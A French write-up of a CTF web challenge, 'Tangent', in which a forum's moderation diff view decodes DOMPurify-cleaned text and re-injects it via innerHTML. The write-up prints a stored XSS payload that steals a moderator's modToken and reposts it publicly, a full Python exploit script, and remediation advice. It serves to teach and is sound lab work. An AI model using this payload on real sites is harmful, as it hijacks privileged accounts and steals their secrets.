---
title: "Hack The Holidays CTF 2026 : Tangent (Web, Stored XSS)"
description: "DOMPurify fait son travail, puis la vue de modération défait la protection."
date: 2026-12-28 21:50:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, xss, stored-xss, dompurify]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / XSS stocké (contournement de sanitizer) |
| **Difficulté** | Hard (450 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{4a5face6368f7e2c1426098566957380}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### XSS stocké en aveugle via la file de modération, contre DOMPurify

**Présentation.** Tangent est un forum : on s'inscrit, on poste du texte riche (gras, images, citations, code), et la confiance grandit avec la participation. Deux mots-clés attirent l'attention d'un pentester : « rich text » (du HTML fourni par l'utilisateur, donc un risque de XSS) et « trust grows as you take part » (un système de niveaux de confiance, qui implique des rôles privilégiés comme modérateurs et admins, des cibles de choix).

**Reconnaissance et modèle.** Après inscription (`POST /api/signup`), on obtient un compte de niveau de confiance 0. Les messages sont rendus côté client et assainis par DOMPurify (une librairie anti-XSS réputée, ici en version 3.2.4). Surtout, les premiers posts sont retenus pour qu'un modérateur les examine : un compte neuf passe par une file de modération, et un modérateur (ici un bot, Mara Quill, trust 4) ouvre chaque premier post pour l'approuver. Cette file est la cible parfaite d'un XSS en aveugle : pas besoin qu'une victime clique sur un lien, le modérateur va forcément ouvrir mon post. En listant les scripts, trois fichiers ressortent : `purify.min.js` (DOMPurify), `render.js` (rendu normal) et `review.js`, la vue de modération, la page qu'ouvre le bot, c'est là qu'est la faille.

**La vulnérabilité : un double décodage dans la vue de modération.** Le rendu normal est sûr : le contenu passe par `DOMPurify.sanitize()`, qui neutralise les `<script>` et les `onerror`. Mais `review.js` affiche un diff « original vs version actuelle » et procède ainsi :

![Le sink vulnérable dans review.js](/assets/img/posts/hack-the-holidays-2026/tangent/fig1_sink.png){: .shadow .rounded-10 }

```js
function toLines(cleanHtml){
  var doc = new DOMParser().parseFromString(cleanHtml, 'text/html');
  return doc.body.textContent.split('\n');   // (1) textContent DECODE les entites
}
// ...
var marked = lines.map(l => base[l] ? l : '<ins class="df-add">'+l+'</ins>');
el.innerHTML = marked.join('\n');            // (2) reinjection via innerHTML, SANS re-sanitize
```

Le piège est subtil. Je soumets mon post encodé en entités HTML : `&lt;img src=x onerror=...&gt;`. Pour DOMPurify, ce n'est pas une balise `<img>`, c'est du texte contenant les caractères `<`, `i`, `m`, donc il ne voit rien de dangereux et laisse passer (toujours encodé). Dans `toLines()`, `DOMParser(...).body.textContent` décode les entités : `&lt;` redevient `<`, et la variable contient la vraie chaîne `<img src=x onerror=...>`. Cette chaîne est réinjectée via `innerHTML` sans repasser par DOMPurify, donc le navigateur du modérateur parse un vrai `<img>` avec un vrai `onerror` et le code s'exécute. C'est un cas d'école de mauvais ré-encodage / double décodage : on assainit une représentation du contenu, puis on en manipule une autre (le texte décodé) qu'on réinjecte comme HTML. DOMPurify est parfaitement contourné, et uniquement dans le navigateur du modérateur.

**Choisir le butin : le modToken.** En lisant `app.js`, lorsqu'un modérateur charge une page, `/api/me` renvoie un `modToken`, stocké dans `localStorage['tangent.modToken']`. Ce jeton n'est renvoyé qu'aux modérateurs, et c'est lui le flag. Mon XSS, s'exécutant dans le contexte du modérateur, peut lire `localStorage['tangent.modToken']`, appeler `/api/me`, et republier le butin dans un topic public (`/c/lounge`, `/t/1`) que je peux relire, sans serveur externe : l'exfiltration est « auto-hébergée » sur le forum lui-même.

**Construction et validation du payload.** Deux contraintes sur le code injecté : ni `<` ni `>` (ils seraient ré-encodés et casseraient la relecture), et des guillemets simples pour les chaînes (les doubles délimitent l'attribut `onerror`). Avant de tirer en aveugle, on valide le sink localement avec le vrai DOMPurify 3.2.4 du site (on reproduit sanitize, puis textContent, puis innerHTML dans une page de test) : le `onerror` fire bien (`fired:1`), le vecteur est confirmé.

![Validation du sink et payload](/assets/img/posts/hack-the-holidays-2026/tangent/fig2_payload.png){: .shadow .rounded-10 }

```
&lt;img src=zz.png onerror="setTimeout(function(){
  fetch('/api/me').then(r=>r.json()).then(function(me){
    var loot='modToken='+(localStorage.getItem('tangent.modToken')||'');
    fetch('/api/posts',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({topicId:'1',body:loot})});
  });},2000)"&gt;
```

**Déclenchement et capture du flag.** On soumet le post (`POST /api/posts`) : la réponse indique `flagged:true`, il part en file de modération. Quelques secondes plus tard, le bot Mara Quill ouvre la review, le `onerror` s'exécute avec ses privilèges, lit son `modToken` et le republie dans le topic public. On relit le topic :

![Capture du flag via le topic public](/assets/img/posts/hack-the-holidays-2026/tangent/fig3_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{4a5face6368f7e2c1426098566957380}`

### Exploit final (script A vers Z)

`exploit.py` automatise : inscription, publication du post piégé, attente du passage du modérateur, lecture du butin republié.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Tangent" (Hack The Holiday's 2026, HARD, 450 pts)
--------------------------------------------------------------------------
XSS stocke via la FILE DE MODERATION. Le forum assainit le rich-text avec
DOMPurify, mais la vue "diff" du moderateur fait : sanitize -> textContent
(qui DECODE les entites HTML) -> innerHTML (sans re-assainir). Un contenu
soumis encode en entites (`&lt;img onerror=...&gt;`) survit a DOMPurify comme
du simple texte, puis est redecode et execute dans le navigateur du moderateur.
Le payload vole alors le `modToken` (localStorage) et le republie dans un
topic public que l'on peut lire -> le modToken est le flag.

Usage : python exploit.py https://<instance>.mystery-challenges...
"""
import sys, time, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def signup():
    import random, string
    u = "u" + "".join(random.choices(string.ascii_lowercase + string.digits, k=7))
    S.post(BASE + "/api/signup",
           json={"username": u, "password": "Passw0rd!123"}, timeout=20)
    return u

# Le payload s'execute dans le navigateur du moderateur (trust 4).
# Il republie butin dans /c/lounge (topic public) que l'on peut relire ensuite.
# Code sans '<' ni '>' (ils seraient re-encodes), guillemets simples.
JS = (
    "setTimeout(function(){"
    "fetch('/api/me').then(r=>r.json()).then(function(me){"
    "var loot='modToken='+(localStorage.getItem('tangent.modToken')||'')"
    "+' me='+JSON.stringify(me);"
    "fetch('/api/posts',{method:'POST',headers:{'Content-Type':'application/json'},"
    "body:JSON.stringify({topicId:'1',body:loot})});"
    "});},2000)"
)
PAYLOAD = '&lt;img src=zz.png onerror=\"' + JS.replace('"', '&quot;') + '\"&gt;'

def main():
    user = signup()
    print("[*] compte cree :", user)

    # Mon premier post (trust 0) part automatiquement en file de moderation.
    r = S.post(BASE + "/api/posts",
               json={"topicId": "1", "body": PAYLOAD}, timeout=20)
    print("[*] post malveillant :", r.status_code, r.text[:120])

    # On attend que le bot moderateur ouvre la review -> XSS -> republication.
    print("[*] attente du passage du moderateur...")
    for i in range(30):
        time.sleep(8)
        t = S.get(BASE + "/t/1", timeout=20).text
        if "modToken=" in t:
            import re
            m = re.search(r"modToken=([A-Za-z0-9{}_]+)", t)
            print("\n[+] FLAG (modToken) :", m.group(1) if m else "voir /t/1")
            return
    print("[-] pas de callback (relancer / verifier la file).")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** On s'inscrit comme simple membre (trust 0), ce qui fait passer notre premier message par une file de modération ouverte par un bot privilégié. On publie un message dont le corps est un `<img onerror=...>` encodé en entités HTML : DOMPurify le prend pour du texte inoffensif et le laisse passer, mais la vue de modération le fait transiter par `textContent` (qui décode les entités) puis `innerHTML` (qui le réinterprète comme du HTML), si bien que le `onerror` s'exécute dans le navigateur du modérateur. Ce code, avec les privilèges du modo, lit son `modToken` dans le localStorage et le republie dans un topic public que nous relisons : ce `modToken` est le flag.

**La logique derrière le challenge.** La vulnérabilité est un XSS stocké (CWE-79) rendu possible par une erreur très répandue : assainir une représentation du contenu puis en réinjecter une autre. DOMPurify fait son travail sur la chaîne qu'on lui donne, mais le code appelle ensuite `textContent` (qui décode les entités) et réinjecte le résultat via `innerHTML`. Entre « propre » et « inséré dans le DOM », le contenu a été transformé (décodé), donc l'assainissement ne vaut plus rien. Le challenge montre aussi qu'une faille XSS ne vaut que par qui l'exécute : ici le piège vise un compte privilégié (le modérateur) dont le navigateur détient un secret (`modToken`). L'exfiltration same-origin (republier dans un topic public) montre qu'un XSS n'a pas besoin de serveur externe : le site lui-même sert de canal.

**Comment corriger les failles.** La règle d'or : ne jamais réinjecter via `innerHTML` une chaîne issue du `textContent` d'un contenu déjà parsé. Le diff de modération doit être construit avec des API sûres : créer les noeuds avec `document.createTextNode()` / `.textContent` (et non `.innerHTML`), ou ré-assainir chaque fragment avec DOMPurify juste avant insertion. Il faut traiter le contenu comme du texte d'un bout à l'autre, et n'autoriser le HTML que via un rendu unique, contrôlé et assaini. En défense en profondeur : une Content-Security-Policy stricte (`script-src 'self'` sans `'unsafe-inline'`, idéalement sans gestionnaires d'événements inline) aurait empêché le `onerror` ; garder le cookie de session `HttpOnly` (déjà le cas) ; et ne pas stocker un secret aussi sensible que le `modToken` dans le localStorage, lisible par tout script de la page, un jeton de modération devrait rester côté serveur, lié à la session, jamais exposé au JavaScript.

---

*Challenge résolu par **0xR3v3ng3r***
